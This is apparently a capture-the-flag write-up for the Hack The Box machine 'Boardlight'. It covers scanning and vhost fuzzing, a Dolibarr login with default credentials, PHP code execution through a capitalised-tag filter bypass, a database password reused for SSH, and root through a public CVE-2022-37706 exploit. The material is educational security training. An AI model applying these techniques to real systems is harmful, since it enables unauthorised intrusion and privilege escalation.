---
name: Boardlight
difficulty: Easy
os: Linux
thumbnail: https://labs.hackthebox.com/storage/avatars/7768afed979c9abe917b0c20df49ceb8.png
active: false
summary: Dolibarr with default credentials, a reused password, and a SUID bug in the Enlightenment desktop.
---

BoardLight is an Easy Linux box. A Dolibarr instance with default admin credentials gives code execution, its config file leaks a database password that a user has reused for SSH, and a SUID binary from the Enlightenment desktop (CVE-2022-37706) finishes the job as root.

Start with an nmap scan:
```bash
$ nmap -sV -sC -vv -p- -oA nmap/boardlight boardlight.htb
```

```bash
Nmap scan report for boardlight.htb (10.129.145.187)
Host is up, received syn-ack (0.060s latency).
Scanned at 2024-05-26 03:30:30 EDT for 41s
Not shown: 65533 closed tcp ports (conn-refused)
PORT   STATE SERVICE REASON  VERSION
22/tcp open  ssh     syn-ack OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    syn-ack Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
|_http-server-header: Apache/2.4.41 (Ubuntu)
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Visiting [http://boardlight.htb](http://boardlight.htb) and reading through the page, the footer gives something away: `© 2020 All Rights Reserved By Board.htb`.

Add `board.htb` to `/etc/hosts` and fuzz for virtual hosts, which turns up a subdomain:
```bash
$ ffuf -u http://board.htb/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories-lowercase.txt -o ffuf.out -H "Host: FUZZ.board.htb" -fc 301 -ac

crm                     [Status: 200, Size: 6360, Words: 397, Lines: 150, Duration: 80ms]
cig-bin                 [Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 57ms]
```

[http://crm.board.htb](http://crm.board.htb) is a login panel for `Dolibarr 17.0.0`, an ERP/CRM suite. It still has the default `admin` / `admin` credentials.

There isn't much to interact with, but code execution is straightforward. Dolibarr's website builder lets you write page content as HTML, and PHP tags slip past its filter when you capitalize them:

1. Create new website
2. Add a new page
3. Edit the HTML source
4. Add php payload and save (bypass php restriction by using "PHP"):

```html
<!-- Enter here your HTML content. Add a section with an id tag and tag contenteditable="true" if you want to use the inline editor for the content  -->
<section id="mysection1" contenteditable="true">
    <?PHP ...payload ?>
</section>
```

# User www-data

With a shell as `www-data`, run linpeas. Nothing jumps out except a running MySQL database.

Dolibarr keeps its database credentials in `/var/www/html/crm.board.htb/htdocs/conf/conf.php`:
```bash
$dolibarr_main_db_host='localhost';
$dolibarr_main_db_port='3306';
$dolibarr_main_db_name='dolibarr';
$dolibarr_main_db_prefix='llx_';
$dolibarr_main_db_user='dolibarrowner';
$dolibarr_main_db_pass='serverfun2$2023!!'
```

# User larissa

The database password is reused for the `larissa` user, so it works over SSH:

```bash
$ ssh larissa@boardlight.htb
larissa@boardlight.htb's password: serverfun2$2023!!
```

linpeas is quiet again. The sudo version is the one tied to "Baron Samedit" (CVE-2021-3156), but it's already patched here.

Grepping linpeas for "light" surfaces a set of root-owned SUID binaries:
```bash
$ grep -i "light" ./linpeas.out
-rwsr-xr-x 1 root root 27K Jan 29  2020 /usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_sys (Unknown SUID binary!)
-rwsr-xr-x 1 root root 15K Jan 29  2020 /usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_ckpasswd (Unknown SUID binary!)
-rwsr-xr-x 1 root root 15K Jan 29  2020 /usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_backlight (Unknown SUID binary!)
-rwsr-xr-x 1 root root 15K Jan 29  2020 /usr/lib/x86_64-linux-gnu/enlightenment/modules/cpufreq/linux-gnu-x86_64-0.23.1/freqset (Unknown SUID binary!)
type=EXECVE msg=audit(1716882284.112:387890): argc=3 a0="ls" a1="-lahtr" a2="/usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_ckpasswd"
```

These belong to Enlightenment, a desktop environment, and this version is vulnerable to CVE-2022-37706. There's a public PoC: [https://github.com/MaherAzzouzi/CVE-2022-37706-LPE-exploit](https://github.com/MaherAzzouzi/CVE-2022-37706-LPE-exploit)

Running it escalates straight to root:
```bash
$ ./exploit.sh
CVE-2022-37706
[*] Trying to find the vulnerable SUID file...
[*] This may take few seconds...
[+] Vulnerable SUID binary found!
[+] Trying to pop a root shell!
[+] Enjoy the root shell :)
mount: /dev/../tmp/: can't find in /etc/fstab.
# whoami
root
```
